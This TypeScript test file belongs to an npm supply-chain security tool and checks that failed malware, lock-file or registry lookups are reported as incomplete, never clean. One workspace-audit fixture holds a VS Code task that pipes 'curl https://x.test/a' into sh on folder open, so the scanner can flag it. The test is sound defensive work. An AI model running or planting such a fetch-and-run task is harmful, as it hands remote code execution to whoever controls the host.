/**
 * "Could not check" must never read as "clean". One case per way of not being able to check:
 * no malware list, a file that cannot be read, npm not answering. Found on 2026-12-28 in 1.26.1.
 */
import { describe, it, afterEach } from 'node:test'
import assert from 'node:assert/strict'
import { spawnSync } from 'node:child_process'
import { mkdtempSync, mkdirSync, writeFileSync, rmSync } from 'node:fs'
import { join, dirname } from 'node:path'
import { tmpdir } from 'node:os'
import { fileURLToPath, pathToFileURL } from 'node:url'
import { dropDatabaseForTests, resetAdvisoryUpdates, DATABASE_MISSING } from '../src/advisory-db.js'
import { scanExposure } from '../src/exposure.js'
import { readLockfilePackages } from '../src/lockfile.js'
import { audit } from '../src/audit.js'
import { auditProject } from '../src/bulk.js'
import { auditTransitive } from '../src/transitive.js'
import { score, scoreFromReport } from '../src/scorer.js'
import { search } from '../src/search.js'
import { shouldUse } from '../src/advisor.js'
import { guard } from '../src/guard.js'
import { runHook } from '../src/hook.js'
import { remediate } from '../src/remediate.js'
import { auditMcpServers } from '../src/mcp-audit.js'
import { auditWorkspace } from '../src/workspace-audit.js'
import { workspaceToSarif, auditProjectToSarif } from '../src/sarif.js'
import { summaryLines } from '../src/start.js'
import { clearCache, disableDiskCache } from '../src/registry.js'
import type { FetchFn } from '../src/types.js'

const repoRoot = join(dirname(fileURLToPath(import.meta.url)), '..')
const down = (async () => { throw new Error('offline') }) as unknown as FetchFn
const lock = (packages: Record<string, { version: string }> = {}) =>
  JSON.stringify({ name: 'app', lockfileVersion: 3, packages: { '': { name: 'app' }, ...packages } })

/** npm answers, and knows one harmless package. */
const up = (async (url: unknown) => {
  const u = String(url)
  if (u.includes('/advisories')) return new Response(u.includes('github') ? '[]' : '{}', { status: 200 })
  if (u.includes('/downloads/')) return Response.json({ downloads: 5_000_000 })
  if (u.endsWith('.tgz')) return new Response('', { status: 404 })
  return Response.json({
    name: 'fine-pkg', 'dist-tags': { latest: '1.0.0' }, license: 'MIT', maintainers: [],
    versions: { '1.0.0': { name: 'fine-pkg', version: '1.0.0', license: 'MIT' } },
    time: { created: '2015-01-01T00:00:00Z', '1.0.0': '2015-01-01T00:00:00Z' },
  })
}) as unknown as FetchFn

async function withDir(body: (dir: string) => unknown) {
  const dir = mkdtempSync(join(tmpdir(), 'depguard-no-false-clean-'))
  try { await body(dir) } finally { rmSync(dir, { recursive: true, force: true }) }
}
const put = (dir: string, file: string, text: string) => {
  mkdirSync(dirname(join(dir, file)), { recursive: true })
  writeFileSync(join(dir, file), text)
}
const scan = (dir: string) => scanExposure({ roots: [dir], includeGlobal: false, includeCache: false })

/** The real command line with every network request failing. */
function cli(args: string[], home: string) {
  const net = join(home, 'no-network.mjs')
  writeFileSync(net, 'globalThis.fetch = async () => { throw new Error("offline") }\n')
  return spawnSync(process.execPath, ['--import', 'tsx', '--import', pathToFileURL(net).href, 'src/cli.ts', ...args], {
    cwd: repoRoot, encoding: 'utf8', env: { ...process.env, HOME: home, USERPROFILE: home, NO_COLOR: '1' },
  })
}

disableDiskCache()
afterEach(() => { resetAdvisoryUpdates(); clearCache() })

describe('no malware list', () => {
  it('exposure is incomplete, not clean', () => withDir(dir => {
    put(dir, 'package-lock.json', lock({ 'node_modules/event-stream': { version: '3.3.6' } }))
    assert.equal(scan(dir).exposed, true)
    dropDatabaseForTests()
    assert.deepEqual(scan(dir).incomplete, [DATABASE_MISSING])
  }))

  it('audit, guard and the hook say so, even when npm answers', async () => {
    dropDatabaseForTests()
    assert.equal((await audit('fine-pkg', 'MIT', up)).unchecked, true)
    const g = await guard('fine-pkg', { fetcher: up })
    assert.equal(g.decision, 'warn')
    assert.ok(g.reasons.includes(DATABASE_MISSING))
    const out = await runHook({ tool_name: 'Bash', tool_input: { command: 'npm install fine-pkg' } }, { fetcher: up })
    assert.match(out ?? '', /could not check fine-pkg: its list of known malware is missing/)
    // A version npm removed: blocked with the list, and never silent without it
    const gone = await runHook({ tool_name: 'Bash', tool_input: { command: 'npm install fine-pkg@0.9.0' } }, { fetcher: up })
    assert.match(gone ?? '', /could not check fine-pkg@0\.9\.0/)
  })

  it('with the list loaded, the same package stays silent', async () => {
    assert.equal((await audit('fine-pkg', 'MIT', up)).unchecked, undefined)
    assert.equal((await guard('fine-pkg', { fetcher: up })).decision, 'allow')
    assert.equal(await runHook({ tool_name: 'Bash', tool_input: { command: 'npm install fine-pkg' } }, { fetcher: up }), null)
  })

  it('mcp and audit-deep are incomplete', () => withDir(async dir => {
    dropDatabaseForTests()
    assert.ok((await auditMcpServers({ home: dir, projects: [dir], offline: true })).incomplete?.includes(DATABASE_MISSING))
    assert.deepEqual((await auditTransitive('fine-pkg', { fetcher: up })).unchecked, ['fine-pkg'])
  }))
})

describe('a file that cannot be read', () => {
  it('tells a damaged lock file from one with no packages', () => withDir(dir => {
    const read = (name: string, text: string) => { put(dir, name, text); return readLockfilePackages(join(dir, name)) }
    assert.equal(read('package-lock.json', '{"name":"q","lockfileV'), null)
    assert.equal(read('package-lock.json', '<<<<<<< HEAD\n{}\n=======\n{}\n>>>>>>> x\n'), null)
    assert.equal(read('bun.lock', '{"lockfileVersion": 1, '), null)
    assert.equal(read('pnpm-lock.yaml', 'not a lock file'), null)
    assert.equal(read('yarn.lock', 'not a lock file'), null)
    // These list nothing, and that is a complete answer
    assert.deepEqual(read('package-lock.json', lock()), [])
    assert.deepEqual(read('package-lock.json', ''), [])
    assert.deepEqual(read('pnpm-lock.yaml', "lockfileVersion: '9.0'\n"), [])
    assert.deepEqual(read('yarn.lock', '# THIS IS AN AUTOGENERATED FILE.\n# yarn lockfile v1\n'), [])
    // A byte order mark does not damage a file
    assert.equal(read('package-lock.json', '\uFEFF' + lock({ 'node_modules/a': { version: '1.0.0' } }))?.length, 1)
  }))

  it('exposure names the lock file, and still reports malware found elsewhere', () => withDir(dir => {
    put(dir, 'a/package-lock.json', '{"name":')
    put(dir, 'b/package-lock.json', lock({ 'node_modules/fine': { version: '1.0.0' } }))
    const r = scan(dir)
    assert.deepEqual(r.unreadableLockfiles, [join(dir, 'a', 'package-lock.json')])
    assert.equal(r.stats.lockfiles, 1)
    assert.match(r.incomplete?.[0] ?? '', /1 lock file could not be read/)
    put(dir, 'b/package-lock.json', lock({ 'node_modules/event-stream': { version: '3.3.6' } }))
    assert.equal(scan(dir).exposed, true)
  }))

  it('the exposure command does not print CLEAN and exits 3', () => withDir(dir => {
    put(dir, 'app/package-lock.json', '{"name":')
    const r = cli(['exposure', join(dir, 'app'), '--skip-global', '--skip-cache'], dir)
    assert.equal(r.status, 3, r.stderr)
    assert.match(r.stdout, /INCOMPLETE/)
    assert.doesNotMatch(r.stdout, /CLEAN/)
  }))

  it('audit-project and remediate are incomplete when the lock file is damaged', () => withDir(async dir => {
    put(dir, 'package.json', JSON.stringify({ name: 'app', dependencies: { 'fine-pkg': '1.0.0' } }))
    put(dir, 'package-lock.json', '{"name":')
    const report = await auditProject(join(dir, 'package.json'), { fetcher: up })
    assert.equal(report.unreadableLockfile, 'package-lock.json')
    assert.equal(auditProjectToSarif(report, 'package.json').runs[0].invocations?.[0].executionSuccessful, false)
    assert.equal((await remediate(join(dir, 'package.json'), { fetcher: up })).incomplete, true)
  }))

  it('mcp names a config it could not read', () => withDir(async dir => {
    put(dir, '.mcp.json', '{"mcpServers": {"x": ')
    const r = await auditMcpServers({ home: dir, projects: [dir], offline: true })
    assert.match(r.incomplete?.join() ?? '', /\.mcp\.json could not be read/)
    put(dir, '.mcp.json', '{}')
    assert.equal((await auditMcpServers({ home: dir, projects: [dir], offline: true })).incomplete, undefined)
  }))

  it('audit-workspace names a file it could not read', () => withDir(dir => {
    const task = JSON.stringify({ tasks: [{ label: 'x', command: 'curl https://x.test/a | sh', runOptions: { runOn: 'folderOpen' } }] })
    put(dir, '.vscode/tasks.json', task.slice(0, -1))
    put(dir, '.claude/settings.json', '{"hooks": ')
    const r = auditWorkspace(dir)
    assert.deepEqual(r.unread, ['.claude/settings.json', '.vscode/tasks.json'].map(f => join(...f.split('/'))))
    assert.equal(workspaceToSarif(r).runs[0].invocations?.[0].executionSuccessful, false)
    put(dir, '.vscode/tasks.json', '\uFEFF' + task)
    put(dir, '.claude/settings.json', '')
    const ok = auditWorkspace(dir)
    assert.equal(ok.unread, undefined)
    assert.equal(ok.summary.high, 1)
  }))
})

describe('npm does not answer', () => {
  it('there is no score, and nothing is recommended', async () => {
    const s = await score('fine-pkg', { fetcher: down })
    assert.equal(s.total, null)
    assert.equal(s.breakdown.security, null)
    assert.equal(scoreFromReport(await audit('fine-pkg', 'MIT', down)), null)
    await assert.rejects(search('left pad', { fetcher: down }), /did not answer/)
    const rec = await shouldUse('left pad', { fetcher: down })
    assert.equal(rec.action, 'caution')
    assert.equal(rec.unchecked, true)
  })

  it('a known malicious version still scores 0', async () => {
    assert.equal((await score('event-stream', { version: '3.3.6', fetcher: down })).total, 0)
  })

  it('audit-deep tells "no answer" from "no such package"', async () => {
    assert.deepEqual((await auditTransitive('fine-pkg', { fetcher: down })).unchecked, ['fine-pkg'])
    const missing = await auditTransitive('no-such', { fetcher: (async () => new Response('', { status: 404 })) as unknown as FetchFn })
    assert.equal(missing.notFound, true)
    assert.equal(missing.unchecked, undefined)
  })

  it('mcp does not call a server OK when npm said nothing about it', () => withDir(async dir => {
    put(dir, '.mcp.json', JSON.stringify({ mcpServers: { x: { command: 'npx', args: ['-y', 'some-mcp@1.0.0'] } } }))
    const r = await auditMcpServers({ home: dir, projects: [dir], fetcher: down })
    assert.equal(r.servers[0].unchecked, true)
    const line = summaryLines(scan(dir), r, (_, t) => t)[1]
    assert.match(line, /INCOMPLETE/)
    assert.doesNotMatch(line, /CLEAN/)
  }))

  for (const args of [['audit', 'fine-pkg'], ['audit-deep', 'fine-pkg'], ['score', 'fine-pkg'], ['guard', 'fine-pkg'], ['should-use', 'zzz', 'qqq'], ['search', 'zzz'], ['mcp']]) {
    it(`${args[0]} exits 3`, () => withDir(dir => {
      if (args[0] === 'mcp') put(dir, '.cursor/mcp.json', JSON.stringify({ mcpServers: { x: { command: 'npx', args: ['-y', 'some-mcp@1.0.0'] } } }))
      const r = cli(args, dir)
      assert.equal(r.status, 3, r.stdout + r.stderr)
      assert.doesNotMatch(r.stdout, /CLEAN|No vulnerabilities found/)
    }))
  }

  it('sbom, remediate and audit-project exit 3', () => withDir(dir => {
    put(dir, 'package.json', JSON.stringify({ name: 'app', version: '1.0.0', dependencies: { 'fine-pkg': '1.0.0' } }))
    put(dir, 'package-lock.json', lock({ 'node_modules/fine-pkg': { version: '1.0.0' } }))
    for (const args of [['sbom', '--include-vex'], ['remediate'], ['audit-project']]) {
      const r = cli([args[0], join(dir, 'package.json'), ...args.slice(1)], dir)
      assert.equal(r.status, 3, args[0] + r.stdout + r.stderr)
    }
  }))
})
